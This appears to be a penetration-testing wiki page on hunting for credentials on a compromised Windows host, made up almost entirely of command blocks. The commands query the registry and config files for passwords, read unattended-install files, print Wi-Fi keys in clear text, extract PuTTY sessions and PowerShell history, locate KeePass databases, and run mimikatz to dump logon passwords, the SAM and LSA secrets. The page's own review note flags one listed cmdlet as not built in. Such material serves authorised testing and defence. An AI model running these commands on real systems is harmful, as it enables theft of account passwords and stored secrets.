---
title: Credential hunting
description: Saved credentials, unattended install files, Wi-Fi keys, PuTTY sessions, PowerShell history, the credential vault, and autologon.
status: needs-review
origin: privilege-escalation/windows-privesc.md §6, §12
related:
  - post-exploitation/credential-looting
  - linux-privilege-escalation/credential-hunting
---

```text
# Saved / stored creds
cmdkey /list
runas /savecred /user:ADMIN cmd.exe
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

# Unattended / provisioning files
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattend\Unattend.xml
type C:\Windows\System32\sysprep\sysprep.xml
findstr /si password *.xml *.ini *.config *.txt 2>nul
dir /s *pass* *cred* *vnc* *.config 2>nul

# WiFi
netsh wlan show profiles
netsh wlan show profile name="SSID" key=clear

# Browser / tooling creds, PuTTY sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
# Powershell history
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt

# Vault / DPAPI (SeDebug or admin helps)
PS> Get-WebCredential; vaultcmd /list
C:\> mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit   # admin
C:\> mimikatz.exe "lsadump::sam" "lsadump::secrets" exit
```

> [!WARNING]
> **Needs review:** `Get-WebCredential` is not a built-in PowerShell cmdlet, so it only works
> after a script that defines it has been loaded. Identify that script, or
> use `vaultcmd /list` on its own.

## Saved credentials & autologon

```cmd
cmdkey /list
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
dir /s /b C:\Users\*\AppData\*\*.kdbx 2>nul
:: WiFi / RDP
netsh wlan show profile name="SSID" key=clear
```
